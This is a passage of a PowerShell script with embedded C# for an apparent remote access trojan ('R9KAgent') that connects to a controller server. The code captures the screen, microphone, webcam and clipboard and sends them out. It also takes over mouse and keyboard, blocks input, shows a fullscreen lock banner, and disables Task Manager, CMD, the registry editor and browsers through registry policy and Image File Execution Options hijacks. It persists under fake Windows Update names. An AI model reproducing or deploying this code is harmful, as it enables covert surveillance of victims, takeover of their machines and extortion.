                    hBmp  = CreateCompatibleBitmap(hDesk, bounds.Width, bounds.Height);
                    hOld  = SelectObject(hMem, hBmp);

                    BitBlt(hMem, 0, 0, bounds.Width, bounds.Height, hDesk, bounds.X, bounds.Y, 0x00CC0020);

                    using (Bitmap raw = Image.FromHbitmap(hBmp))
                    using (MemoryStream ms = new MemoryStream(80 * 1024)) {
                        if (maxW > 0 && raw.Width > maxW) {
                            int newH = (int)(raw.Height * ((float)maxW / raw.Width));
                            using (Bitmap scaled = new Bitmap(maxW, newH, raw.PixelFormat))
                            using (Graphics g = Graphics.FromImage(scaled)) {
                                g.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.Low;
                                g.CompositingMode   = System.Drawing.Drawing2D.CompositingMode.SourceCopy;
                                g.DrawImage(raw, 0, 0, maxW, newH);
                                EnsureJpegCodec(quality);
                                scaled.Save(ms, jpgCodec, jpgParams);
                            }
                        } else {
                            EnsureJpegCodec(quality);
                            raw.Save(ms, jpgCodec, jpgParams);
                        }
                        return ms.ToArray();
                    }
                } catch { return null; }
                finally {
                    if (hOld  != IntPtr.Zero) SelectObject(hMem, hOld);
                    if (hBmp  != IntPtr.Zero) DeleteObject(hBmp);
                    if (hMem  != IntPtr.Zero) DeleteDC(hMem);
                    if (hDesk != IntPtr.Zero) ReleaseDC(IntPtr.Zero, hDesk);
                }
            }
        }

        static void StartAudio() {
            if (isAudioRunning) return;
            isAudioRunning = true;
            Thread t = new Thread(() => {
                try {
                    IMMDeviceEnumerator enumerator = (IMMDeviceEnumerator)new MMDeviceEnumeratorComObject();
                    IMMDevice device;
                    int hr = enumerator.GetDefaultAudioEndpoint(0, 1, out device);
                    if (hr != 0 || device == null) { Send(globalWriter, "AUDIO_ERR: Nenhum dispositivo padrao."); isAudioRunning = false; return; }
                    Guid IID_IAudioClient = new Guid("1CB9AD4C-DBFA-4c32-B178-C2F568A703B2");
                    IAudioClient audioClient;
                    hr = device.Activate(ref IID_IAudioClient, 23, IntPtr.Zero, out audioClient);
                    if (hr != 0 || audioClient == null) { isAudioRunning = false; return; }
                    IntPtr pFormat;
                    hr = audioClient.GetMixFormat(out pFormat);
                    if (hr != 0 || pFormat == IntPtr.Zero) { isAudioRunning = false; return; }
                    WAVEFORMATEX wfx = (WAVEFORMATEX)Marshal.PtrToStructure(pFormat, typeof(WAVEFORMATEX));
                    hr = audioClient.Initialize(0, 0x00020000, 10000000, 0, pFormat, IntPtr.Zero);
                    if (hr != 0) { CoTaskMemFree(pFormat); isAudioRunning = false; return; }
                    Guid IID_IAudioCaptureClient = new Guid("C8ADBD64-E71E-48a0-A4DE-185C395CD317");
                    IAudioCaptureClient captureClient;
                    hr = audioClient.GetService(ref IID_IAudioCaptureClient, out captureClient);
                    if (hr != 0 || captureClient == null) { CoTaskMemFree(pFormat); isAudioRunning = false; return; }
                    audioClient.Start();
                    bool sentFmt = false;
                    while (isAudioRunning && globalWriter != null) {
                        Thread.Sleep(10);
                        uint packetSize;
                        hr = captureClient.GetNextPacketSize(out packetSize);
                        if (hr != 0) { Thread.Sleep(100); continue; }
                        while (packetSize > 0 && isAudioRunning) {
                            IntPtr pData; uint numFrames; uint flags; ulong pos, qpc;
                            hr = captureClient.GetBuffer(out pData, out numFrames, out flags, out pos, out qpc);
                            if (hr != 0) break;
                            if (numFrames > 0) {
                                int bytes = (int)(numFrames * wfx.nBlockAlign);
                                byte[] buffer = new byte[bytes];
                                Marshal.Copy(pData, buffer, 0, bytes);
                                bool isFloat = (wfx.wFormatTag == 3);
                                if (wfx.wFormatTag == 0xFFFE && wfx.wBitsPerSample == 32) isFloat = true;
                                if (isFloat) {
                                    int samples = bytes / 4;
                                    byte[] pcm16 = new byte[samples * 2];
                                    for (int i = 0; i < samples; i++) {
                                        float f = BitConverter.ToSingle(buffer, i * 4);
                                        if (f >  1.0f) f =  1.0f;
                                        if (f < -1.0f) f = -1.0f;
                                        short s = (short)(f * 32767.0f);
                                        pcm16[i * 2]     = (byte)(s & 0xFF);
                                        pcm16[i * 2 + 1] = (byte)((s >> 8) & 0xFF);
                                    }
                                    buffer = pcm16;
                                }
                                if (!sentFmt) { Send(globalWriter, "AUDIO_FMT:" + wfx.nSamplesPerSec + ":" + wfx.nChannels + ":16"); sentFmt = true; }
                                Send(globalWriter, "AUDIO:" + Convert.ToBase64String(buffer));
                            }
                            captureClient.ReleaseBuffer(numFrames);
                            hr = captureClient.GetNextPacketSize(out packetSize);
                            if (hr != 0) break;
                        }
                    }
                    audioClient.Stop();
                    CoTaskMemFree(pFormat);
                } catch (Exception ex) {
                    Send(globalWriter, "AUDIO_ERR: " + ex.Message);
                } finally { isAudioRunning = false; }
            });
            t.SetApartmentState(ApartmentState.STA);
            t.IsBackground = true;
            t.Start();
        }

        static string CaptureWebcam() {
            IntPtr capWnd = IntPtr.Zero;
            string tempBmp = Path.Combine(Path.GetTempPath(), "r9k_cam_" + Guid.NewGuid().ToString("N") + ".bmp");
            try {
                capWnd = capCreateCaptureWindow("R9KCap", 0, 0, 0, 640, 480, IntPtr.Zero, 0);
                if (capWnd == IntPtr.Zero) return null;
                if (SendMessage(capWnd, WM_CAP_DRIVER_CONNECT, IntPtr.Zero, IntPtr.Zero) == IntPtr.Zero) return null;
                SendMessage(capWnd, WM_CAP_GRAB_FRAME, IntPtr.Zero, IntPtr.Zero);
                IntPtr r = SendMessage(capWnd, WM_CAP_FILE_SAVEDIB, IntPtr.Zero, tempBmp);
                if (r == IntPtr.Zero || !File.Exists(tempBmp)) return null;
                EnsureJpegCodec(70);
                using (Bitmap bmp = new Bitmap(tempBmp)) {
                    int maxW = 1280;
                    Bitmap finalBmp = bmp;
                    if (bmp.Width > maxW) {
                        int nw = maxW, nh = (int)(bmp.Height * ((float)maxW / bmp.Width));
                        finalBmp = new Bitmap(nw, nh);
                        using (Graphics g = Graphics.FromImage(finalBmp)) {
                            g.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.Bilinear;
                            g.DrawImage(bmp, 0, 0, nw, nh);
                        }
                    }
                    using (MemoryStream ms = new MemoryStream()) {
                        finalBmp.Save(ms, jpgCodec, jpgParams);
                        if (finalBmp != bmp) finalBmp.Dispose();
                        return Convert.ToBase64String(ms.ToArray());
                    }
                }
            } catch { return null; }
            finally {
                if (capWnd != IntPtr.Zero) {
                    try { SendMessage(capWnd, WM_CAP_DRIVER_DISCONNECT, IntPtr.Zero, IntPtr.Zero); } catch {}
                    try { DestroyWindow(capWnd); } catch {}
                }
                try { if (File.Exists(tempBmp)) File.Delete(tempBmp); } catch {}
            }
        }

        static string GetClipboardText() {
            for (int i = 0; i < 5; i++) {
                if (OpenClipboard(IntPtr.Zero)) {
                    try {
                        IntPtr h = GetClipboardData(CF_UNICODETEXT);
                        if (h == IntPtr.Zero) return "";
                        IntPtr p = GlobalLock(h);
                        if (p == IntPtr.Zero) return "";
                        try { return Marshal.PtrToStringUni(p); }
                        finally { GlobalUnlock(h); }
                    } finally { CloseClipboard(); }
                }
                Thread.Sleep(50);
            }
            return null;
        }

        static bool SetClipboardText(string text) {
            for (int i = 0; i < 5; i++) {
                if (OpenClipboard(IntPtr.Zero)) {
                    try {
                        if (!EmptyClipboard()) return false;
                        int bytes = (text.Length + 1) * 2;
                        IntPtr h = GlobalAlloc(GMEM_MOVEABLE, (UIntPtr)bytes);
                        if (h == IntPtr.Zero) return false;
                        IntPtr p = GlobalLock(h);
                        if (p == IntPtr.Zero) { GlobalFree(h); return false; }
                        byte[] buf = Encoding.Unicode.GetBytes(text + "\0");
                        Marshal.Copy(buf, 0, p, buf.Length);
                        GlobalUnlock(h);
                        if (SetClipboardData(CF_UNICODETEXT, h) == IntPtr.Zero) { GlobalFree(h); return false; }
                        return true;
                    } finally { CloseClipboard(); }
                }
                Thread.Sleep(50);
            }
            return false;
        }

        static void ProcessCommand(string cmd, StreamWriter myWriter) {
            try {
                if (cmd == "stream_start") { streaming = true; return; }
                if (cmd == "stream_stop")  { streaming = false; Send(myWriter, "STREAM_STOPPED"); return; }
                if (cmd == "audio_start")  { StartAudio(); Send(myWriter, "AUDIO_ON"); return; }
                if (cmd == "audio_stop")   { isAudioRunning = false; Send(myWriter, "AUDIO_OFF"); return; }
                if (cmd == "webcam") {
                    string b64 = CaptureWebcam();
                    Send(myWriter, b64 != null ? "WEBCAM:" + b64 : "CAM_ERR:no_camera");
                    return;
                }
                if (cmd == "monitor_next") {
                    int n = Screen.AllScreens.Length;
                    if (n > 1) { currentScreen = (currentScreen + 1) % n; Send(myWriter, "MONITOR:" + currentScreen + "/" + n); }
                    else { Send(myWriter, "MONITOR:1/1"); }
                    return;
                }
                if (cmd.StartsWith("clip_sync ")) {
                    try {
                        string b64 = cmd.Substring(10);
                        string txt = Encoding.UTF8.GetString(Convert.FromBase64String(b64));
                        bool changed = false;
                        lock (clipLock) { if (txt != lastClipboardText) { lastClipboardText = txt; changed = true; } }
                        if (changed) SetClipboardText(txt);
                    } catch {}
                    return;
                }
                if (cmd == "reboot")   { Send(myWriter, "REBOOTING");     Thread.Sleep(200); Process.Start("shutdown", "/r /f /t 0"); return; }
                if (cmd == "shutdown") { Send(myWriter, "SHUTTING_DOWN"); Thread.Sleep(200); Process.Start("shutdown", "/s /f /t 0"); return; }
                if (cmd == "logoff")   { Send(myWriter, "LOGGING_OFF");   Thread.Sleep(200); Process.Start("shutdown", "/l /f"); return; }

                if (cmd == "lock_mouse")   { targetX = Cursor.Position.X; targetY = Cursor.Position.Y; isLocked = true;  BlockInput(true);  Send(myWriter, "MOUSE_TRAVADO"); return; }
                if (cmd == "unlock_mouse") { isLocked = false; BlockInput(false); Send(myWriter, "MOUSE_SOLTO"); return; }
                if (cmd == "screenshot") {
                    byte[] j = CaptureScreenJpeg(1920, 90);
                    if (j != null) Send(myWriter, "SCREEN:" + Convert.ToBase64String(j));
                    return;
                }
                if (cmd == "ping") { Send(myWriter, "PONG"); return; }

                if (cmd.StartsWith("move ")) {
                    string[] p = cmd.Split(' ');
                    int nx = int.Parse(p[1]); int ny = int.Parse(p[2]);
                    targetX = SystemInformation.VirtualScreen.Left + (int)((nx / 65535.0) * SystemInformation.VirtualScreen.Width);
                    targetY = SystemInformation.VirtualScreen.Top + (int)((ny / 65535.0) * SystemInformation.VirtualScreen.Height);
                    hasNewPos = true;
                    lastMoveTick = sw.ElapsedMilliseconds;
                }
                else if (cmd == "md 1") { INPUT[] i = new INPUT[1]; i[0].type = 0; i[0].U.mi.dwFlags = 0x0002; SendInput(1, i, Marshal.SizeOf(typeof(INPUT))); Thread.Sleep(50); }
                else if (cmd == "mu 1") { INPUT[] i = new INPUT[1]; i[0].type = 0; i[0].U.mi.dwFlags = 0x0004; SendInput(1, i, Marshal.SizeOf(typeof(INPUT))); Thread.Sleep(50); }
                else if (cmd == "md 2") { INPUT[] i = new INPUT[1]; i[0].type = 0; i[0].U.mi.dwFlags = 0x0008; SendInput(1, i, Marshal.SizeOf(typeof(INPUT))); Thread.Sleep(50); }
                else if (cmd == "mu 2") { INPUT[] i = new INPUT[1]; i[0].type = 0; i[0].U.mi.dwFlags = 0x0010; SendInput(1, i, Marshal.SizeOf(typeof(INPUT))); Thread.Sleep(50); }
                else if (cmd.StartsWith("kd ")) { INPUT[] i = new INPUT[1]; i[0].type = 1; i[0].U.ki.wVk = (ushort)byte.Parse(cmd.Substring(3)); SendInput(1, i, Marshal.SizeOf(typeof(INPUT))); }
                else if (cmd.StartsWith("ku ")) { INPUT[] i = new INPUT[1]; i[0].type = 1; i[0].U.ki.wVk = (ushort)byte.Parse(cmd.Substring(3)); i[0].U.ki.dwFlags = 2; SendInput(1, i, Marshal.SizeOf(typeof(INPUT))); }
                else if (cmd == "banner_on") {
                    if (bannerThread != null && bannerThread.IsAlive) return;
                    bannerThread = new Thread(() => {
                        try {
                            Image bgImg = null;
                            try {
                                using (var wc = new WebClient()) {
                                    wc.Headers.Add("User-Agent", "Mozilla/5.0");
                                    byte[] imgBytes = wc.DownloadData("https://i.imgur.com/7PjKabp.jpeg?v=1");
                                    using (MemoryStream ms = new MemoryStream(imgBytes)) { bgImg = Image.FromStream(ms); }
                                }
                            } catch {}
                            Form f = new Form();
                            f.FormBorderStyle = FormBorderStyle.None; f.WindowState = FormWindowState.Maximized;
                            f.TopMost = true; f.ShowInTaskbar = false; f.BackColor = Color.Black;
                            if (bgImg != null) { f.BackgroundImage = bgImg; f.BackgroundImageLayout = ImageLayout.Stretch; }
                            else f.Controls.Add(new Label { Text = "SISTEMA BLOQUEADO", ForeColor = Color.Red, Font = new Font("Arial", 48), Dock = DockStyle.Fill, TextAlign = ContentAlignment.MiddleCenter });
                            f.KeyPreview = true; f.KeyDown += (s, e) => { e.SuppressKeyPress = true; };
                            bannerForm = f; Application.Run(f);
                        } catch {}
                    });
                    bannerThread.SetApartmentState(ApartmentState.STA);
                    bannerThread.IsBackground = true;
                    bannerThread.Start();
                    Send(myWriter, "BANNER_ON");
                    return;
                }
                if (cmd == "banner_off") {
                    Form f = bannerForm;
                    if (f != null) { try { f.BeginInvoke(new Action(() => f.Close())); } catch {} bannerForm = null; }
                    Thread bt = bannerThread;
                    if (bt != null) { try { bt.Join(2000); } catch {} bannerThread = null; }
                    Send(myWriter, "BANNER_OFF");
                    return;
                }
                if (cmd == "uninstall") {
                    BlockInput(false); UnblockAllApps();
                    try {
                        string dir = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData) + @"\Microsoft\Windows\Caches";
                        foreach (string sub in Directory.GetDirectories(dir)) {
                            string leaf = sub.Substring(sub.Length - 8);
                            string runName = "WinUpdateSvc_" + leaf;
                            try { using (RegistryKey rk = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true)) { if (rk != null) rk.DeleteValue(runName, false); } } catch {}
                            try { using (RegistryKey rk = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true)) { if (rk != null) rk.DeleteValue(runName, false); } } catch {}
                            try { Process.Start("schtasks", "/delete /tn MicrosoftWindowsUpdateService_" + leaf + " /f").WaitForExit(); } catch {}
                            try { Process.Start("schtasks", "/delete /tn MicrosoftWindowsUpdateBoot_" + leaf + " /f").WaitForExit(); } catch {}
                            try { Process.Start("schtasks", "/delete /tn \"\\Microsoft\\Windows\\Application Experience\\MicrosoftCompatibilityAppraiser_" + leaf + "\" /f").WaitForExit(); } catch {}
                            string startup = Environment.GetFolderPath(Environment.SpecialFolder.Startup);
                            string sv = Path.Combine(startup, runName + ".vbs");
                            if (File.Exists(sv)) { try { File.SetAttributes(sv, FileAttributes.Normal); File.Delete(sv); } catch {} }
                            foreach (var f in Directory.GetFiles(sub)) { try { File.SetAttributes(f, FileAttributes.Normal); File.Delete(f); } catch {} }
                        }
                        try {
                            using (RegistryKey k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", true)) {
                                if (k != null) {
                                    k.SetValue("PromptOnSecureDesktop",     1, RegistryValueKind.DWord);
                                    k.SetValue("ConsentPromptBehaviorAdmin", 5, RegistryValueKind.DWord);
                                    k.SetValue("ConsentPromptBehaviorUser",  3, RegistryValueKind.DWord);
                                }
                            }
                        } catch {}
                    } catch {}
                    Environment.Exit(0);
                }
                if (cmd == "block_apps")   { BlockAllApps();   Send(myWriter, "APPS_BLOQUEADOS");   return; }
                if (cmd == "unblock_apps") { UnblockAllApps(); Send(myWriter, "APPS_DESBLOQUEADOS"); return; }
            } catch {}
        }

        static void BlockAllApps() {
            try { Process.Start("taskkill", "/F /IM explorer.exe").WaitForExit(); } catch {}
            string[] browsers = { "chrome", "msedge", "firefox", "opera", "brave" };
            foreach (var b in browsers) { try { Process.Start("taskkill", "/F /IM " + b + ".exe").WaitForExit(); } catch {} }
            using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer")) {
                key.SetValue("NoViewOnDrive", 0x03FFFFFF, RegistryValueKind.DWord);
                key.SetValue("NoRun", 1, RegistryValueKind.DWord);
                key.SetValue("NoDesktop", 1, RegistryValueKind.DWord);
            }
            using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\System")) {
                key.SetValue("DisableTaskMgr", 1, RegistryValueKind.DWord);
                key.SetValue("DisableRegistryTools", 1, RegistryValueKind.DWord);
            }
            using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\Policies\Microsoft\Windows\System")) {
                key.SetValue("DisableCMD", 1, RegistryValueKind.DWord);
            }
            using (RegistryKey key = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\Policies\Microsoft\Windows\System")) {
                key.SetValue("DisableCMD", 1, RegistryValueKind.DWord);
            }
            string[] apps = { "chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe", "notepad.exe", "wordpad.exe", "calc.exe", "mspaint.exe", "explorer.exe" };
            foreach (var app in apps) {
                try { using (RegistryKey key = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\" + app)) { key.SetValue("Debugger", "svchost.exe"); } } catch {}
            }
        }

        static void UnblockAllApps() {
            using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", true)) {
                if (key != null) { key.DeleteValue("NoViewOnDrive", false); key.DeleteValue("NoRun", false); key.DeleteValue("NoDesktop", false); }
            }
            using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\System", true)) {
                if (key != null) { key.DeleteValue("DisableTaskMgr", false); key.DeleteValue("DisableRegistryTools", false); }
            }
            using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Policies\Microsoft\Windows\System", true)) {
                if (key != null) key.DeleteValue("DisableCMD", false);
            }
            using (RegistryKey key = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Policies\Microsoft\Windows\System", true)) {
                if (key != null) key.DeleteValue("DisableCMD", false);
            }
            string[] apps = { "chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe", "notepad.exe", "wordpad.exe", "calc.exe", "mspaint.exe", "explorer.exe" };
            foreach (var app in apps) {
                try { Registry.LocalMachine.DeleteSubKeyTree(@"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\" + app, false); } catch {}
            }
            try { Process.Start("explorer.exe"); } catch {}
        }
    }
"@ -ReferencedAssemblies $refs -IgnoreWarnings
}

[R9KAgent]::Start($serverIP, $serverPort)
